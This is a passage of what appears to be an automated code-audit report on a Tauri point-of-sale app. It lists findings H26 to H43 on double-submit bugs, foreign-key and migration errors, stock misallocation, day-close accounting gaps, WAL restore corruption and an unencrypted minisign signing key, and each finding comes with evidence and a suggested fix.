> InwardPage has no `busy`/`submitting` state at all. `submit()` reads `lines` and fires `createInward` with no re-entrancy check, and both Save buttons are gated only on `disabled={lines.length === 0}` — never on an in-flight save. `submit()` is additionally reachable from three input paths that can fire in quick succession: the Save button (line 473), `useFormShortcuts({ onSubmit: () => void submit() })` (line 257), and `useGlobalShortcuts({ onSave: () => void submit() })` (line 280). Concretely: stocker receives 20 tins of Asian Royale at ₹850, presses F9, the IPC round-trip takes ~400ms on an encrypted DB, nothing on screen changes (no spinner, button still enabled), so they press F9 again. Two `create_inward` calls commit. `stock_movements` gets two +20 rows, the trigger drives `stock_balances` to 40 tins that do not physically exist, and the vendor payable is ₹34,000 instead of ₹17,000. Nothing later reconciles this — the second inward is a legitimate-looking record. `ReturnPage.tsx:281` (`if (submitting) return;`) and `SalesPage.tsx:154` (`if (!canSave || busy) return;`) both guard this exact way, so the omission here is an oversight, not a design choice. Confirmed untested: `tests/frontend/` has `useInwardDraft.test.ts` (hook only) and `InwardDetailPage.test.tsx`, but nothing mounts InwardPage.

**Evidence**

```
async function submit(): Promise<PurchaseCreated | null> {
    const inwardLines = toInwardLines(lines);
    if (inwardLines.length === 0) {
      toast.warning("Pick at least one item before saving");
      return null;
    }
    const req: NewPurchase = { vendor_id: vendorId, notes: notes || null, lines: inwardLines };
    try {
      const res = await toast.promise(createInward(req), {

(and the only gating on the buttons, lines 471-480:)
        <Button
          type="button"
          onClick={() => void submit()}
```

**Suggested fix**

Add `const [busy, setBusy] = useState(false)` to InwardPage; open `submit()` with `if (busy) return; setBusy(true);` and clear it in a `finally`; add `|| busy` to both Save buttons' `disabled` and pass `loading={busy}`.


### H27. Enter on the Inward entry pad does not add the line — it finalizes the whole purchase instead

- **Where:** `src/pos/purchases/InwardPage.tsx:256`
- **Dimension:** react

**Failure scenario**

> `useFormShortcuts` is called without `submitOnEnter`, which defaults to `true` (src/lib/shortcuts/useFormShortcuts.ts:18). That registers an Enter shortcut with `allowInInputs: true` and `preventDefault: submitOnEnter` (useFormShortcuts.ts:36-48), and `useShortcut` attaches it to `window` and calls `e.preventDefault()` before invoking the handler (src/lib/shortcuts.ts:52-54). Implicit form submission is the default action of the Enter keydown, so preventing the default cancels the entry pad's `<form onSubmit>` entirely. Concretely: stocker scans an item, the entry pad opens with qty autofocused (line 561), they type `12` and press Enter expecting the line to be added — the page itself tells them to (line 499: `Tab through fields · {editingIndex != null ? "Enter to update" : "Enter to add"}`). Instead `commitEntry()` never runs, the item is silently dropped from the pad's pending state, and `submit()` runs: with an empty `lines` they get "Pick at least one item before saving", and with lines already committed from earlier scans the entire inward is finalized to the DB mid-entry, missing the item they were typing. The same handler also sits on the vendor input, whose own `onKeyDown` Enter branch (lines 355-370) calls `e.preventDefault(); e.stopPropagation();` — but `stopPropagation` on a React synthetic handler cannot stop a native listener already bound on `window`, so typing a vendor name and pressing Enter also fires `submit()`. `SalesPage.tsx:121` passes `submitOnEnter: false` for exactly this reason; InwardPage does not.

**Evidence**

```
  useFormShortcuts({
    onSubmit: () => void submit(),
    onCancel: () => {
      if (lines.length === 0) return;
      draft.clearLines();
      setStatus("Draft cleared");
    },
  });

(the entry pad it collides with, lines 517-523:)
          <form
            className="border-b border-primary/20 bg-primary/5 px-4 py-3"
            data-testid="inward-entry"
            onSubmit={(event) => {
```

**Suggested fix**

Pass `submitOnEnter: false` to `useFormShortcuts` in InwardPage, matching SalesPage — the entry pad already has a native `<form onSubmit>` so Enter is handled by the browser.


### H28. Alert retention GC always fails: alert_roles/alert_reads use ON DELETE NO ACTION, so DELETE FROM alerts violates the FK and rolls back the whole alert refresh

- **Where:** `src-tauri/src/db/schema_final.sql:782`
- **Dimension:** schema

**Failure scenario**

> Runtime has `PRAGMA foreign_keys = ON` (db/mod.rs:85). A low-stock alert is raised, later resolved (restock), and 30 days pass. The owner opens any screen that calls `cmd_refresh_alerts` (alerts.rs:498-521). It runs inside `with_conn_immediate` (db/mod.rs:1718-1740 — `BEGIN IMMEDIATE` … `ROLLBACK` on Err). `cleanup_resolved_alerts` executes the DELETE, the surviving `alert_roles` row makes SQLite raise `FOREIGN KEY constraint failed`, the `?` propagates, and the transaction ROLLBACKs — discarding `refresh_low_stock_alerts`, `refresh_day_close_alerts` and `refresh_backup_alerts` that ran just before it (alerts.rs:503-505). From that day forward the alert panel never updates again and the alerts table grows without bound. Reproduced verbatim against sqlite3: `DELETE FROM alerts WHERE resolved_at IS NOT NULL AND resolved_at < 99999;` -> `Error: stepping, FOREIGN KEY constraint failed (19)`.

**Evidence**

```
schema_final.sql:781-785
CREATE TABLE alert_roles (
  alert_id INTEGER NOT NULL REFERENCES alerts(id) ON DELETE NO ACTION,
  role     TEXT    NOT NULL CHECK(role IN ('owner','cashier','stocker')),
  PRIMARY KEY (alert_id, role)
);

schema_final.sql:791-796 (alert_reads) has the same `REFERENCES alerts(id) ON DELETE NO ACTION`.

src-tauri/src/commands/alerts.rs:216-222
pub fn cleanup_resolved_alerts(conn: &rusqlite::Connection, retention_days: u32) -> Result<usize, AppError> {
    let cutoff = now_ms() - (retention_days as i64) * 24 * 60 * 60 * 1000;
    let rows = conn.execute(
        "DELETE FROM alerts WHERE resolved_at IS NOT NULL AND resolved_at < ?1",
```

**Suggested fix**

Change both child FKs to `REFERENCES alerts(id) ON DELETE CASCADE` in schema_final.sql (and add a guarded table-rebuild migration for existing installs), or delete alert_reads/alert_roles rows for the cutoff set before deleting from alerts.


### H29. M-INLINE-020 opens a transaction before `PRAGMA foreign_keys = OFF`, so the pragma is a no-op and DROP TABLE sale_items hits a live FK from sale_return_lines

- **Where:** `src-tauri/src/db/mod.rs:746`
- **Dimension:** schema
- **Severity:** high *(raised as critical, corrected by impact review)*
- **Corroborated:** DUP-FKPRAGMA — txn + schema found the same pragma-in-transaction bug

**Failure scenario**

> A shop whose DB still predates the 'unit' -> 'pcs' rename (guard at mod.rs:736-744 true) is also old enough that `sales` lacks 'fbill' and `sale_items` still carries the old polymorphic CHECK, so M-INLINE-015 and M-INLINE-018 both run first and each leaves `foreign_keys = ON`. M-INLINE-020 then issues BEGIN, its `PRAGMA foreign_keys = OFF` is silently ignored (documented SQLite behaviour inside a transaction), and `DROP TABLE IF EXISTS sale_items` performs its implicit DELETE FROM with FK enforcement live. Any single recorded customer return leaves a `sale_return_lines.sale_item_id` row pointing at it, so the drop raises `FOREIGN KEY constraint failed`; the closure returns Err, mod.rs:789-790 rolls back and returns the error out of `Db::open`. The app cannot start, and retrying reproduces it every launch.

**Evidence**

```
mod.rs:746-781
                conn.execute_batch("BEGIN")?;
                let result: Result<(), rusqlite::Error> = (|| {
                    ...
                    conn.execute_batch(
                        "PRAGMA foreign_keys = OFF;
                         CREATE TABLE sale_items_new ( ... );
                         INSERT INTO sale_items_new ... FROM sale_items;
                         DROP TABLE IF EXISTS sale_items;
                         ALTER TABLE sale_items_new RENAME TO sale_items;
                         ...
                         PRAGMA foreign_keys = ON;",

The same file states the rule it violates, at mod.rs:1594-1596:
```

**Suggested fix**

Move `conn.execute_batch("PRAGMA foreign_keys = OFF;")?;` to before `BEGIN` and restore it after COMMIT/ROLLBACK — exactly the pattern migrate_text_timestamps_to_ms already uses at mod.rs:1596-1619.


### H30. `low_stock_only` filter on the paged items list is a correlated subquery re-aggregating stock_balances per candidate row — 555 ms to return 25 rows

- **Where:** `src-tauri/src/commands/items.rs:673`
- **Dimension:** sql
- **Corroborated:** DUP-LOWSTOCK — sql + perf measured the same query

**Failure scenario**

> The outer reference `i.min_stock` inside the HAVING makes the subquery correlated, so SQLite cannot materialize it once — it re-runs the full `GROUP BY item_id` aggregation of `stock_balances` for every candidate item row. The sibling `list_items` at :576-582 avoids this by pushing the lookup inside as `(SELECT min_stock FROM items i2 WHERE i2.id = item_id)`, which is uncorrelated with respect to the outer query and gets materialized once. I built an 8,000-item / 8,000-balance replica with the live indexes. EXPLAIN on the paged form: `SEARCH i USING INDEX idx_items_is_active_name` + `CORRELATED LIST SUBQUERY 1 -> SCAN stock_balances`. Concretely: a stocker opens Items and ticks the "Low stock only" filter with 8,000 active items -> returning the first 25 rows took **555 ms measured**; the uncorrelated form returned 500 rows in **9 ms**. Cost is O(items x stock_balances) and doubles with catalogue size; the `total` count query runs the same predicate a second time on the same page load.

**Evidence**

```
// commands/items.rs:671-677
if low_stock_only {
    wheres.push(
        "i.id IN (SELECT item_id FROM stock_balances GROUP BY item_id HAVING SUM(qty) <= i.min_stock)"
            .to_string(),
    );
}

// commands/items.rs:576-582 -- the sibling non-paged list_items gets this right
"i.id IN (SELECT item_id FROM stock_balances GROUP BY item_id \
  HAVING SUM(qty) <= (SELECT min_stock FROM items i2 WHERE i2.id = item_id))"
```

**Suggested fix**

Copy the working expression from `items.rs:576-582` verbatim into the paged branch: `"i.id IN (SELECT item_id FROM stock_balances GROUP BY item_id HAVING SUM(qty) <= (SELECT min_stock FROM items i2 WHERE i2.id = item_id))"`. Same semantics, one materialized pass.


### H31. Recording a customer payment never invalidates ["customer-outstanding", id]; the displayed balance visibly reverts

- **Where:** `src/domain/customers/CustomerPaymentForm.tsx:50`
- **Dimension:** state

**Failure scenario**

> `["customer-outstanding", id]` is read in exactly two places — here and src/domain/customers/CustomerDetail.tsx:23 — and is invalidated in zero places (grep over src/ returns only those two useQuery sites). The mutation result is stashed in component state (`setOutstanding(out)`) instead of written back to the cache. Concrete: Ramesh owes ₹5,000. Open Customer → Detail: query fetches 500000 paise at t=0. Click Record payment: CustomerPaymentForm mounts on the *same* key, data is fresh, shows ₹5,000. Pay ₹2,000 → success; the form's confirmation panel renders `<Money paise={outstanding.outstanding} />` = ₹3,000 from local state. Close (App.tsx:963 clears the target). Reopen Ramesh's detail at t≈20 s: same key, dataUpdatedAt 20 s old < staleTime 30 s, so no refetch — the screen shows ₹5,000 again. The balance appears to have un-paid itself. The same key is equally stale after a credit sale, which also raises outstanding (`invalidateStockViews` in SalesPage.tsx:211 does not touch it).

**Evidence**

```
  } = useQuery({
    queryKey: ["customer-outstanding", customer.id],
    queryFn: () => customerOutstanding(customer.id),
  });
…
      setOutstanding(out);
      setPref("customerPayment:lastMode", mode);
      onSaved?.(out);
```

**Suggested fix**

After a successful `recordCustomerPayment`, and in SalesPage's createSale success handler, invalidate the key: add an `invalidateCustomerOutstanding(qc, id)` helper next to `invalidateList` in src/lib/query/invalidateList.ts and call it (plus `invalidateListMetrics(qc, "cmd_customer_metrics")`).


### H32. Sales check stock across ALL locations but always deduct from the lowest-id active location, driving one location permanently negative while another keeps phantom stock

- **Where:** `src-tauri/src/commands/sales/helpers.rs:407`
- **Dimension:** stock
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> Shop creates location "Shop" first (id 1), then "Godown" (id 2). `list_locations` orders by name (locations.rs:39-41 `ORDER BY name COLLATE NOCASE`), so InwardPage's default is `locs[0]` = "Godown" (useInwardDraft/InwardPage.tsx:98-101). Owner books 100 L of Asian Apcolite inward -> stock_movements(+100, location 2); stock_balances = {(item,2): 100}. Cashier sells 10 L. `deduct_stock_for_line` reads SUM(qty) over all locations = 100 >= 10, passes, then writes the movement at `default_location` = 1 (lowest active id, NOT is_default, NOT the item's primary_location_id). stock_balances becomes {(item,1): -10, (item,2): 100}. After a month of trading: Godown shows 100 on the shelf report though nothing was ever picked from it, and Shop shows -240 for goods that were physically sold. `cmd_adjust_stock` can no longer reduce Shop (purchases.rs:474-487 refuses `current + qty < 0`), and the item list hides it because items.rs:561 reports `SUM(qty)` across locations (-10 + 100 = 90, which looks correct). Physical count at either bin can never be reconciled to the ledger.

**Evidence**

```
// helpers.rs:407-423 — availability summed across every location, movement written to one
let available: f64 = tx
    .query_row(
        "SELECT COALESCE(SUM(qty), 0.0) FROM stock_balances WHERE item_id = ?1",
        params![item_id], |r| r.get(0),
    )
    .unwrap_or(0.0);
if available < requested { ... return Err(SaleError::InsufficientStock { ... }); }
insert_stock_movement(tx, item_id, default_location, -requested,
    StockMovementKind::Sale, Some(sale_id), None, now_epoch_ms(), user_id)?;

// final_sale.rs:77-81 and quotation.rs:114-118 — where default_location comes from
let default_location: i64 = c.query_row(
    "SELECT id FROM locations WHERE is_active = 1 ORDER BY id LIMIT 1",
```

**Suggested fix**

Deduct per line from the line's own stock location and check availability there: resolve the location from `items.primary_location_id` (falling back to `locations.is_default`, then lowest id) and scope the availability query with `AND location_id = ?2` so the check and the write address the same bin. Both call sites (`final_sale.rs:77`, `quotation.rs:114`) and `deduct_stock_for_line` must move together.


### H33. convert_quotation never marks the quotation converted, so one quotation can be converted to N final invoices, deducting stock N times

- **Where:** `src-tauri/src/commands/sales/quotation.rs:141`
- **Dimension:** stock
- **Severity:** high *(raised as critical, corrected by impact review)*
- **Corroborated:** DUP-QUOT — stock + txn + ux + state + arch all landed on convert_quotation

**Failure scenario**

> Cashier opens quotation QTN-0007 (5 L Apcolite) and clicks "Convert to invoice". Invoice #101 is created and stock drops 100 -> 95. The toast fires, `refreshRecent()` re-lists the same row, and because the backend never changed its status the row still renders as a quotation with the Convert button enabled (SalesPage.tsx:286 `if (sale.status !== "quotation") return;` passes again). A double-click, a retry after a slow first call, or simply reopening the quotation tomorrow produces invoice #102 with the same lines: stock drops to 90 for goods that left the shop once, and the customer now has two outstanding invoices for the same 5 L. Nothing in the backend, the DB (no unique index on `sales.converted_from_id`), or the UI blocks the second call. The regression test `src-tauri/tests/rust/sales.rs:141` is literally named `convert_quotation_creates_new_final_sale_without_deducting_stock_twice` but only ever calls `convert_quotation` once, so the name asserts a property nothing checks.

**Evidence**

```
// quotation.rs:141-143 — the ONLY guard, and it never becomes false
if status != "quotation" {
    return Err(SaleError::NotAQuotation(qid, status));
}
// ... inserts a NEW sales row status='final' with converted_from_id = qid,
// copies sale_items, calls deduct_stock_for_line per line (quotation.rs:231).
// The whole file contains no `UPDATE sales SET status` — the source row stays 'quotation'.

// src/pos/sales/SaleDetailPage.tsx:184-193 — button stays live forever
{isQuotation && onConvert ? (
  <Button ... onClick={() => onConvert(sale)}>Convert to invoice</Button>
) : null}
```

**Suggested fix**

Inside the same transaction, after inserting the final sale, `UPDATE sales SET status='converted' WHERE id = ?1 AND status='quotation'` and abort if `rows_affected != 1`; back it with `CREATE UNIQUE INDEX idx_sales_converted_from ON sales(converted_from_id) WHERE converted_from_id IS NOT NULL` so a concurrent or repeated call fails at the DB. Extend the test to call convert twice and assert the second returns `NotAQuotation` and stock stays at 95.


### H34. create_inward accepts a deactivated location while adjust_stock rejects one, so stock can be booked into a bin no one can adjust or see in the picker

- **Where:** `src-tauri/src/commands/purchases.rs:373`
- **Dimension:** stock
- **Severity:** high *(raised as medium, corrected by impact review)*
- **Note:** only one verifier completed for this finding (a verifier agent crashed); confirmed by reproduction, not re-checked for impact.

**Failure scenario**

> Owner retires the "Old Godown" bin (locations.rs:148 `UPDATE locations SET is_active = 0`). A cashier still has an unsaved inward draft persisted from before the change — `useInwardDraft.ts:36,116` stores `location_id` per line in the draft, and `InwardPage.tsx:98-100` only re-picks the default when the saved id is missing from the *active* list, leaving already-drafted lines on id 3. Saving posts +80 L into location 3. `list_locations(false)` never returns it, so the bin is invisible in every picker; `cmd_adjust_stock` refuses to touch it (`!loc_active`); sales will never deduct from it (they use the lowest *active* id). The 80 L is permanently stranded in the ledger while still inflating `items.current_qty` and `inventory_turnover`.

**Evidence**

```
// purchases.rs:373-383 — create_inward: existence only, no is_active
let loc_exists: bool = c
    .query_row(
        "SELECT 1 FROM locations WHERE id = ?1",
        params![l.location_id],
        |_| Ok(true),
    )
    .optional()
    .map_err(PurchaseError::Db)?
    .unwrap_or(false);
if !loc_exists {
    return Err(PurchaseError::LocationNotFound(i, l.location_id));
}

```

**Suggested fix**

Use the same predicate as `adjust_stock` in `create_inward`: `SELECT is_active FROM locations WHERE id = ?1` and reject when false. The single shared check belongs in one helper both call sites use, since these two are the only writers of `location_id` on the purchase path.


### H35. stock_balances has no constraint forbidding negative quantities, so every mislocated deduction corrupts the ledger silently instead of failing loudly

- **Where:** `src-tauri/src/db/schema_final.sql:407`
- **Dimension:** stock
- **Severity:** high *(raised as medium, corrected by impact review)*
- **Note:** only one verifier completed for this finding (a verifier agent crashed); confirmed by reproduction, not re-checked for impact.

**Failure scenario**

> There is exactly one negative-stock guard in the whole write surface — `purchases.rs:474-487` in `adjust_stock` — and it is per-location. The three other writers that can push a balance below zero (the sale path via `deduct_stock_for_line`, the items-CSV stock-set at import.rs:508, and any cross-location combination of the two) have no per-location check, and the table accepts the result without complaint. Concretely, the state from finding #1 — `(item, location 1, qty = -10)` — is written, committed, and read back by `stock_report` as a normal row. The upsert in `stock_movements_ai` (`qty = stock_balances.qty + excluded.qty`) has no floor either. Had the column carried `CHECK(qty >= 0)`, the very first cross-location sale would have aborted the transaction at the point of the bug instead of nine months of drift later; instead the corruption is discoverable only by a human comparing bins to the screen.

**Evidence**

```
CREATE TABLE stock_balances (
  item_id          INTEGER NOT NULL REFERENCES items(id) ON DELETE NO ACTION,
  location_id      INTEGER NOT NULL REFERENCES locations(id) ON DELETE NO ACTION,
  qty              REAL NOT NULL DEFAULT 0,
  last_movement_id INTEGER REFERENCES stock_movements(id) ON DELETE NO ACTION,
  updated_at       INTEGER NOT NULL,
  PRIMARY KEY (item_id, location_id)
);
-- contrast: the ledger rows DO carry a constraint
--   qty REAL NOT NULL CHECK(qty <> 0)   (schema_final.sql:386)
```

**Suggested fix**

Add `CHECK(qty >= 0)` to `stock_balances.qty` as a new migration step, after a one-time reconciliation pass that nets out existing negatives. The constraint fires inside `stock_movements_ai`, so every writer — sales, imports, adjustments, returns — inherits the guard through the trigger rather than needing its own copy. Fix findings #1, #3 and #5 first, or the constraint will simply start rejecting ordinary sales.


### H36. docs/SELF_UPDATE.md's key ceremony uses `minisign -G -W`, which DISABLES password encryption, while calling it "with a non-empty password"

- **Where:** `docs/SELF_UPDATE.md:94`
- **Dimension:** supply
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> minisign's `-W` flag is documented as "do not encrypt/decrypt the secret key with a password" — it suppresses the prompt entirely, so "the password you typed at the `-W` prompt" (line 103-104) describes a prompt that never appears. The artifact in the tree proves the ceremony was followed literally: minisign.key carries kdf_alg=0x0000 with zero salt/opslimit/memlimit. Step 3 then instructs pasting that unencrypted keybox verbatim into secrets.TAURI_SIGNING_PRIVATE_KEY, so the GitHub secret is a bare Ed25519 seed with no second factor — any CI log leak, cache-poisoning step, or compromised action reads the key directly rather than a passphrase-wrapped blob. Worse, the CI preflight cannot catch it: .github/workflows/ci.yml:287 runs `minisign -S -s "$KEY" ... < "$WORK/pw"`, and for a passwordless key minisign never reads stdin, so the step prints "ok: updater secrets decrypt and pubkey matches" no matter what TAURI_SIGNING_PRIVATE_KEY_PASSWORD contains. Rotation (line 119, "as above") reproduces the identical defect, so the incident response to finding #1 mints another plaintext key.

**Evidence**

```
2. Generate the keypair with a non-empty password (Tauri CLI requires it):
   ```bash
   minisign -G -p minisign.pub -s minisign.key -W
   ```
   `minisign.key` is the encrypted private key (base64 + comment header);
   `minisign.pub` is the public key (also base64 + comment header).
3. Set two GitHub repository secrets (Settings → Secrets and variables → Actions):
   - `TAURI_SIGNING_PRIVATE_KEY` — contents of `minisign.key` (the entire
     keybox file, not just the base64 payload).
   - `TAURI_SIGNING_PRIVATE_KEY_PASSWORD` — the password you typed at
     the `-W` prompt.

...and the Rotation section, line 119:
1. Generate a new keypair with `minisign -G` as above.
```

**Suggested fix**

Drop `-W` from lines 96 and 119 (plain `minisign -G -p minisign.pub -s minisign.key` prompts for and enforces a password), correct line 98's "encrypted private key" claim and line 104's "`-W` prompt", and change step 2 to write the key to a path outside the worktree. Make ci.yml's preflight actually assert encryption — e.g. reject a key whose decoded bytes 2..4 are not `Sc` — so a passwordless key fails the release build instead of passing it.


### H37. The migration round-trip fixture starts at M-INLINE-038, leaving 001–038 with no data-preservation coverage

- **Where:** `src-tauri/tests/rust/db_migration_roundtrip.rs:44`
- **Dimension:** tests
- **Severity:** high *(raised as medium, corrected by impact review)*
- **Note:** only one verifier completed for this finding (a verifier agent crashed); confirmed by reproduction, not re-checked for impact.

**Failure scenario**

> The fixture applies the *current* `schema_final.sql` and then un-applies exactly two migrations (039 and 040), so the "old" database is at M-INLINE-038. `src-tauri/src/db/mod.rs` contains 32 distinct `M-INLINE-0xx` markers spanning 001 through 040. Every migration from 001 to 038 therefore runs only against a database that already has the final shape (a no-op) and never against a database with the shape it was actually written for, holding real rows. The file's own comment asserts "One representative old state is enough — reproducing every historical version buys nothing the chain itself does not already guarantee," which is the claim under test, not a justification. Concretely: a shop still on the 0.1.x schema upgrades; a migration in the 010–030 range that does `CREATE TABLE x_new; INSERT INTO x_new SELECT ... FROM x; DROP TABLE x;` and drops a column in the SELECT loses that column's data on the customer's machine, and nothing in CI would have run it against a populated old table.

**Evidence**

```
fn build_old_schema_db(path: &std::path::Path) {
    let c = keyed(path);
    c.execute_batch(SCHEMA_FINAL).expect("schema_final");
    ...
    // -- Age the schema backwards -----------------------------------------
    // M-INLINE-040: settings had no backup knobs.
    c.execute_batch(
        "ALTER TABLE settings DROP COLUMN backup_interval_hours;\
         ALTER TABLE settings DROP COLUMN backup_retention_count;",
    )
    .expect("un-apply M-INLINE-040");
```

**Suggested fix**

Check a byte-frozen `.db` fixture for the oldest schema still in the field into `src-tauri/tests/fixtures/`, seeded with a sale + payments + stock movements, and run `Db::open` over it asserting the same row-level survivals this test already checks for the 038 case.


### H38. Day-close lock is never enforced — sales and returns can be written into an already-closed day

- **Where:** `src-tauri/src/commands/day_close.rs:355`
- **Dimension:** time
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> `lock_state` / `cmd_lock_state` is the only lock primitive and has zero callers: `grep -rn "cmd_lock_state" src/` returns only `src/lib/security/acl.ts:202` and `src/lib/security/acl.generated.ts:141` (ACL tables), never an `invoke`. `grep -rn day_close src-tauri/src/commands/` shows no sale, return, or edit path consulting day_close at all (only alerts.rs, reports.rs and a comment in backup.rs). Concretely: cashier closes 2026-09-21 at 21:00, counted cash ₹10,000, variance ₹0. At 21:30 a walk-in pays ₹500 cash. `final_sale.rs:71` writes `date = sale.date.unwrap_or_else(today)` = '2026-09-21'. The day_close row is already written and `trigger_day_close_shop` (day_close.rs:539) rejects a second close with `AlreadyClosed`. So `cash_sales_paise` permanently under-reports by ₹500, and the next day's carry-forward `last_opening_shop` reads `actual_cash_paise` = ₹10,000, so the ₹500 never enters the cash trail on any day. Separately, `lock_state` filters `user_id = ?1`, which can never match a shop-mode row (`user_id` is NULL there), so even if it were wired up it would report `is_locked = false` for every single-cashier shop.

**Evidence**

```
pub fn lock_state(db: &Db, user_id: i64, date: &str) -> Result<DayLockState, DayCloseError> {
    db.with_conn(|c| -> Result<DayLockState, DayCloseError> {
        let row: Option<i64> = c
            .query_row(
                "SELECT id FROM day_close WHERE user_id = ?1 AND day = ?2",
```

**Suggested fix**

Add a day-lock check inside the `with_conn_immediate` transaction of `final_sale.rs`, `quotation.rs::convert_quotation` and `return_sale.rs`: `SELECT 1 FROM day_close WHERE day = ?1 AND location_id = ?2` (no user_id predicate, so shop-mode rows match) and reject with a `DayLocked` error unless the caller is an owner. Fix `lock_state`'s predicate to `(user_id = ?1 OR user_id IS NULL)` so shop-mode closes register as locked.


### H39. Shop-mode close stores all-users cash while the confirmation screen shows only the closer's cash

- **Where:** `src-tauri/src/commands/day_close.rs:529`
- **Dimension:** time

**Failure scenario**

> `trigger_day_close_auto_mode` routes to `trigger_day_close_shop` whenever `count_active_cashiers() <= 1`, and that path sums EVERY user's cash. But the form that the operator approves computes its figures from a per-user call: DayClosePage.tsx:212 `cashSalesFor(user.id, date)`, then line 242 `const expected = useMemo(() => openingPaise + (summary?.cash_sales_paise ?? 0) + cashInPaise - cashOutPaise, ...)` and line 250 `const variance = countedPaise - expected;`. Concretely, a shop with one active cashier plus a selling owner: cashier rings ₹6,000 cash, owner rings ₹2,000 cash, opening ₹1,000. The cashier opens Day Close — the UI shows expected ₹7,000, they count the drawer's ₹9,000 and the screen reports a ₹2,000 SURPLUS, prompting a recount. They confirm anyway; the backend computes expected ₹9,000 and stores `variance_paise` = 0. The number the operator approved and the number in the ledger differ by ₹2,000, in opposite directions.

**Evidence**

```
    let summary = cash_sales_all_users_for(db, &day)?;
    let closing = closing_cash(opening, summary.cash_sales_paise, req.cash_in, req.cash_out);
    let var = variance(req.counted_cash, closing);
```

**Suggested fix**

Have the form call the same aggregation the save will use: add a `cmd_cash_sales_all_users_for` (the function `cash_sales_all_users_for` at day_close.rs:203 already exists) and select between it and `cashSalesFor` in DayClosePage.tsx based on the already-fetched `cashierCount`, matching the `<= 1` dispatch in `trigger_day_close_auto_mode`.


### H40. The expenses figure in every report is hard-coded to zero

- **Where:** `src-tauri/src/commands/day_close.rs:471`
- **Dimension:** time

**Failure scenario**

> Both insert paths bind the literal zero to `expenses_paise` — day_close.rs:471 (per-cashier) and day_close.rs:563 (shop). Money actually paid out of the drawer goes to a different column, `cash_out_paise` (bound at day_close.rs:478 with the comment "B2 fix: was incorrectly bound to expenses_paise"). But the report still reads the dead column: reports.rs:486 `"SELECT COALESCE(SUM(expenses_paise), 0) FROM day_close WHERE day BETWEEN ?1 AND ?2"`. Concretely, a shop records ₹3,000 of cash-out over a week (rent, tea, courier); `cmd_expense_summary` for that week returns `grand_total: 0`, so the dashboard reports ₹0 expenses and any profit figure derived from it is overstated by ₹3,000. The referenced replacement (`cash_movement_categories`, created at db/mod.rs:839) exists but no code writes expense rows against it either.

**Evidence**

```
                0i64, // expenses_paise: 0 in v1; replaced by cash_movement_categories in Phase B
```

**Suggested fix**

Point `expense_summary` at the column that is actually written: `SELECT COALESCE(SUM(cash_out_paise), 0) FROM day_close WHERE day BETWEEN ?1 AND ?2`, and drop `expenses_paise` from the DayClose struct and inserts rather than leaving a permanently-zero column that reads like data.


### H41. convert_quotation creates a final sale but never writes sale_payments, so day close silently omits the whole tender

- **Where:** `src-tauri/src/commands/sales/quotation.rs:106`
- **Dimension:** txn
- **Severity:** high *(raised as critical, corrected by impact review)*
- **Corroborated:** DUP-QUOT — stock + txn + ux + state + arch all landed on convert_quotation

**Failure scenario**

> Cashier makes a ₹5,000 quotation (create_quotation at quotation.rs:51 DOES insert sale_payments, but those rows hang off a row whose status stays 'quotation', which cash_sales_impl filters out). Customer accepts; cashier hits Convert. convert_quotation inserts a new sales row with status='final', paid_amount=500000, payment_modes_json=[{"mode":"cash","amount":500000}], copies the lines and deducts stock — but inserts zero sale_payments rows. Every other final-sale path writes them (final_sale.rs:125, fbill.rs:124, fbill.rs:203, edit.rs:142); this one is the sole omission. At day close, cash_sales_impl (day_close.rs:210) joins sale_payments to sales and finds nothing for that sale, so cash_sales_paise is ₹5,000 short. closing_cash = opening + cash_sales + cash_in − cash_out is ₹5,000 low, and variance = counted_cash − closing reports a phantom ₹5,000 SURPLUS in the drawer. The day_close row is then persisted with wrong cash_sales_paise/closing_cash_paise/variance_paise forever. Every converted quotation, every day.

**Evidence**

```
// convert_quotation's transaction ends here — sale_items copied, stock deducted, no sale_payments insert:
                deduct_stock_for_line(c, StockLineRef { kind: kind.as_str(), item_id, formula_id, qty }, default_location, new_id, user_id)?;
            }
            drop(rows);
            drop(stmt);
            Ok((new_id, cust))
        })?;
    Ok(new_id)
}

// day_close.rs:216 — the ONLY source day close reads tenders from:
        let mut stmt = c.prepare(
            "SELECT sp.mode, sp.amount_paise
             FROM sale_payments sp
```

**Suggested fix**

Insert the payment splits into sale_payments inside convert_quotation's existing with_conn_immediate closure, immediately after the sales INSERT and before the item loop, exactly as create_quotation does at quotation.rs:90-98 (loop over req.payment_modes binding new_id, pm.mode, pm.amount, now_epoch, user_id).


### H42. atomic_swap replaces the live WAL-mode database file but leaves the stale -wal/-shm sidecars beside it

- **Where:** `src-tauri/src/backup.rs:424`
- **Dimension:** txn
- **Severity:** high *(raised as critical, corrected by impact review)*

**Failure scenario**

> The live DB runs in WAL mode (db/mod.rs:84 `PRAGMA journal_mode = WAL`), so `paintkiduakan.db-wal` and `-shm` exist on disk with uncheckpointed frames from the CURRENT database. Owner restores a backup: atomic_swap renames paintkiduakan.db → paintkiduakan.prev and moves the decrypted snapshot into paintkiduakan.db. The -wal and -shm files are never touched. On the next open of paintkiduakan.db, SQLite finds a valid, non-empty WAL (its header carries its own salt/checksums and is never cross-checked against the main file) and replays those frames — pages from the PRE-restore database — into the freshly restored file. Result: a mixed database, i.e. exactly the corruption the restore was meant to undo. The codebase already knows the rule: wipe_existing_setup (commands/recovery.rs:22-25) explicitly removes `db-wal` and `db-shm` before writing a new DB; atomic_swap does not.

**Evidence**

```
pub fn atomic_swap(live_db: &Path, new_db: &Path) -> BackupResult<std::path::PathBuf> {
    let prev_path = live_db.with_extension("prev");
    // ponytail: remove stale .prev if present — rename fails if dest exists
    if prev_path.exists() {
        log::warn!("removing stale .prev: {}", prev_path.display());
        fs::remove_file(&prev_path)?;
    }
    fs::rename(live_db, &prev_path)?;

    // Prefer atomic rename; fall back to copy+delete so a cross-filesystem
    // restore still succeeds.
    if fs::rename(new_db, live_db).is_err() {
        fs::copy(new_db, live_db)?;
        fs::remove_file(new_db)?;
```

**Suggested fix**

In atomic_swap, after the rename of new_db into place, remove `live_db.with_extension("db-wal")` and `live_db.with_extension("db-shm")` (ignoring NotFound), the same way commands/recovery.rs:22-25 does. Better: checkpoint-and-close the live connection first, then swap, then delete the sidecars.


### H43. The money database runs synchronous=NORMAL in WAL after the project already fixed this exact data-loss bug in the keystore with synchronous=FULL

- **Where:** `src-tauri/src/db/mod.rs:89`
- **Dimension:** txn

**Failure scenario**

